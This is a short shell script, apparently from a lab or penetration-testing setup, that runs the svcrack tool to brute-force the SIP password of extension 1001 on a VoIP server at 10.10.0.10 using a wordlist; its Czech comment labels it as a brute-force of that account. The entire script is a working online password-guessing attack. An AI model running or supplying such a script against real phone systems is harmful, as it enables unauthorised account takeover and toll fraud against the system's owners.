#!/bin/sh
# Brute-force registrace uctu 1001
TARGET=10.10.0.10
svcrack -u 1001 -d /scripts/wordlist.txt udp://$TARGET:5060
